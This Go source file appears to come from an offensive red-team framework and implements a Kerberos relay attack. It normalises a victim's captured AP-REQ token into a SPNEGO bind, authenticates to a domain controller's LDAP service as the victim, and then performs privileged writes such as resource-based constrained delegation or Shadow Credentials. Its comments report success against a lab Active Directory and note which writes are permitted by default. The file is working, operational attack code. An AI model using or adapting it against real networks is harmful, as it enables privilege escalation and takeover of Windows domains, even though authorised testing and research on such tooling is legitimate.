package relay

import (
	"bufio"
	"fmt"
)

// Kerberos relay leg — the "KrbRelay" objective.
//
// Unlike NTLM (a three-message NEGOTIATE→CHALLENGE→AUTHENTICATE handshake, see
// session.go / ldap_target.go Negotiate+Authenticate), a Kerberos relay is
// ONE-SHOT: the coercing front-end (the Windows BOF, bof-src/krbrelay) captures
// a single AP-REQ GSS token from the victim (the machine account authenticating
// to a rogue local service via COM activation) and hands it to us. We wrap it in
// a SASL GSS-SPNEGO bind (LDAP) or an HTTP Negotiate header (ADCS web enrollment)
// and — the instant the bind/enrollment succeeds — perform the privileged action
// (RBCD write, Shadow-Credentials write, or ESC8 certificate request).
//
// HONESTY / SCOPE:
//
//   - VERIFIABLE (pure-Go, KAT-tested): the GSS Kerberos AP-REQ token framing
//     (mech OID 1.2.840.113554.1.2.2 + TOK_ID 0x0001 + AP-REQ), the SPNEGO
//     NegTokenInit that advertises Kerberos and carries that token, the
//     normalisation of the three shapes the BOF may hand us (bare AP-REQ,
//     GSS-wrapped AP-REQ, already-complete SPNEGO token), and every action's
//     byte builder (RBCD descriptor, KeyCredentialLink blob, ESC8 CSR + request).
//   - E2E-VERIFIED against real AD (GOAD, E2E Test 12 Nachtrag, LDAP path): (a) a
//     live DC accepting the relayed Kerberos GSS-SPNEGO bind — proven against a real
//     winterfell DC with LDAP signing / channel binding NOT enforced; a KDC-issued
//     castelblack$ AP-REQ, fed through the genuine KRB1 frame into this bridge, was
//     accepted, landing an RBCD write (read-back-verified) and a DC-accepted
//     KeyCredentialLink blob (both cleaned up). Honest finding: RBCD machine
//     self-write is default-permitted; KeyCredentialLink self-write is
//     default-DENIED (INSUFF_ACCESS) — Shadow-Cred needs a write-capable principal.
//   - STILL LAB-ONLY / un-exercised: (b) the second SASL leg some DCs demand
//     (saslBindInProgress → empty finalising bind) — winterfell completed the bind
//     in ONE leg, so this branch has code but was not triggered on that path; the
//     ADCS/ESC8 HTTPS-enrollment leg (no CA exercised in that lab, EPA condition
//     unproven); (c) the Windows-side coercion + SSPI capture, which only the BOF
//     can do (execute-verified up to the AD boundary — the AP-REQ for the AD-relay
//     Nachtrag was minted operator-side, bridge-only).
//
// This mirrors antroguy/KrbRelayBof: their BOF does the Windows coercion + RPC
// intercept + SSPI capture and streams the AP-REQ to a Python relay server; here
// the BOF streams it over the mesh to this Go relay engine instead.

// oidKerberos5 is the Kerberos V5 GSS mechanism OID 1.2.840.113554.1.2.2,
// encoded as a complete OID TLV (tag 0x06). This is the mech advertised inside
// SPNEGO and the mech OID inside the GSS-API Kerberos token wrapper.
var oidKerberos5 = []byte{0x06, 0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x12, 0x01, 0x02, 0x02}

// GSS-API Kerberos AP-REQ token id (RFC 4121 §4.1): the two bytes 0x01 0x00
// prefix the AP-REQ inside the mech-specific token.
var gssKrbTokIDAPReq = []byte{0x01, 0x00}

// AP-REQ is [APPLICATION 14] → tag 0x6e.
const tagAPReq byte = 0x6e

// KerberosTarget is the authenticated leg of a Kerberos relay. It is one-shot:
// RelayAPReq drives a single captured AP-REQ through to the privileged action on
// a fresh connection, then the target is spent (Close scrubs it). LDAPTarget and
// the ESC8 HTTP-enrollment target both implement it.
type KerberosTarget interface {
	// RelayAPReq forwards the victim's captured GSS/AP-REQ token to the real
	// target and, on a successful bind/enrollment, runs the configured action.
	// gssToken may be a bare AP-REQ, a GSS-wrapped AP-REQ, or a complete SPNEGO
	// token — it is normalised internally.
	RelayAPReq(gssToken []byte) error
	// Close tears down the target connection and scrubs state.
	Close() error
}

// gssKerberosAPReq wraps a bare AP-REQ ([APPLICATION 14]) in the GSS-API mech
// token: [APPLICATION 0] { Kerberos-mech-OID, TOK_ID(0x0001), AP-REQ }.
func gssKerberosAPReq(apreq []byte) []byte {
	inner := append(append([]byte{}, oidKerberos5...), gssKrbTokIDAPReq...)
	inner = append(inner, apreq...)
	return derTLV(0x60, inner)
}

// containsOID reports whether the DER buffer b contains the complete OID TLV oid
// somewhere in its (possibly nested) structure. Used to sniff which wrapper the
// BOF handed us without a full parse.
func containsOID(b, oid []byte) bool {
	if len(oid) == 0 || len(b) < len(oid) {
		return false
	}
	for i := 0; i+len(oid) <= len(b); i++ {
		if equalBytes(b[i:i+len(oid)], oid) {
			return true
		}
	}
	return false
}

func equalBytes(a, b []byte) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

// normalizeKerberosGSS coerces the token the BOF captured into the SPNEGO
// mechToken we bind with, and reports whether the input was ALREADY a complete
// SPNEGO token (in which case it is used verbatim and must not be re-wrapped).
//
// Three accepted shapes:
//   - complete SPNEGO ([APPLICATION 0] containing the SPNEGO OID) → verbatim
//   - GSS-wrapped Kerberos token ([APPLICATION 0] containing the Kerberos OID)
//     → used as the SPNEGO mechToken
//   - bare AP-REQ ([APPLICATION 14], tag 0x6e) → GSS-wrapped, then mechToken
func normalizeKerberosGSS(token []byte) (mechToken []byte, alreadySPNEGO bool, err error) {
	if len(token) < 2 {
		return nil, false, fmt.Errorf("relay: kerberos token too short (%d bytes)", len(token))
	}
	switch token[0] {
	case 0x60: // [APPLICATION 0] — a GSS-API token; disambiguate by inner OID.
		switch {
		case containsOID(token, oidSPNEGO):
			return token, true, nil // already SPNEGO — bind with it verbatim
		case containsOID(token, oidKerberos5):
			return token, false, nil // GSS Kerberos token — use as mechToken
		default:
			return nil, false, fmt.Errorf("relay: GSS token carries neither SPNEGO nor Kerberos OID")
		}
	case tagAPReq: // bare AP-REQ — wrap it in the GSS Kerberos mech token
		return gssKerberosAPReq(token), false, nil
	default:
		return nil, false, fmt.Errorf("relay: unrecognised kerberos token (tag 0x%02x; want 0x60 GSS or 0x6e AP-REQ)", token[0])
	}
}

// spnegoClientInitKerberos builds the client's initial SASL GSS-SPNEGO token for
// a Kerberos bind: a NegTokenInit advertising the Kerberos mech and carrying the
// (normalised) GSS Kerberos token as its mechToken. If the BOF already gave us a
// complete SPNEGO token it is returned verbatim.
func spnegoClientInitKerberos(token []byte) ([]byte, error) {
	mechToken, alreadySPNEGO, err := normalizeKerberosGSS(token)
	if err != nil {
		return nil, err
	}
	if alreadySPNEGO {
		return mechToken, nil
	}
	mechTypes := derTLV(0x30, oidKerberos5)          // MechTypeList ::= SEQUENCE OF OID
	mechCtx := derTLV(0xA0, mechTypes)               // [0] mechTypes
	mechTok := derTLV(0xA2, derTLV(0x04, mechToken)) // [2] mechToken OCTET STRING
	initSeq := derTLV(0x30, append(mechCtx, mechTok...))
	negInit := derTLV(0xA0, initSeq) // [0] negTokenInit
	inner := append(append([]byte{}, oidSPNEGO...), negInit...)
	return derTLV(0x60, inner), nil // [APPLICATION 0] IMPLICIT SEQUENCE
}

// RelayAPReq implements KerberosTarget for LDAPTarget: open a fresh connection,
// bind with the victim's AP-REQ over SASL GSS-SPNEGO, and — once bound — run the
// configured privileged write (RBCD / Shadow-Credentials). One-shot.
func (t *LDAPTarget) RelayAPReq(gssToken []byte) error {
	t.mu.Lock()
	defer t.mu.Unlock()
	if t.conn != nil {
		return fmt.Errorf("relay: LDAP target already in use (kerberos relay is one-shot)")
	}
	spnego, err := spnegoClientInitKerberos(gssToken)
	if err != nil {
		return err
	}
	conn, err := t.dial()
	if err != nil {
		return fmt.Errorf("relay: dial LDAP %s: %w", t.addr, err)
	}
	t.conn = conn
	t.br = bufio.NewReader(conn)

	code, err := t.sendRecvBind(spnego)
	if err != nil {
		t.closeLocked()
		return err
	}
	// Some DCs complete the GSS-SPNEGO negotiation in one leg (resultCode 0);
	// others return saslBindInProgress with the AP-REP in serverSaslCreds and
	// expect an empty finalising bind. We honour both. The one-leg path is
	// E2E-verified against real AD (GOAD winterfell completed the bind in one leg,
	// resultCode 0 — E2E Test 12 Nachtrag); the empty finalising-bind branch below
	// stays un-exercised (winterfell never returned saslBindInProgress on that path).
	if code == ldapResultSaslBindInProgress {
		t.log("relay/ldap-krb: server returned saslBindInProgress; sending finalising bind")
		code, err = t.sendRecvBind(nil)
		if err != nil {
			t.closeLocked()
			return err
		}
	}
	if code != ldapResultSuccess {
		t.closeLocked()
		return fmt.Errorf("relay: LDAP target rejected relayed Kerberos bind (resultCode %d — LDAP signing/channel binding may be enforced)", code)
	}
	t.bound = true

	if t.action == nil {
		t.log("relay/ldap-krb: bind as victim OK (no action configured — bind-only relay)")
		return nil
	}
	if err := t.runAction(); err != nil {
		t.closeLocked()
		return fmt.Errorf("relay: LDAP %s action failed: %w", t.action.Name(), err)
	}
	t.log("relay/ldap-krb: %s", t.action.Success())
	return nil
}
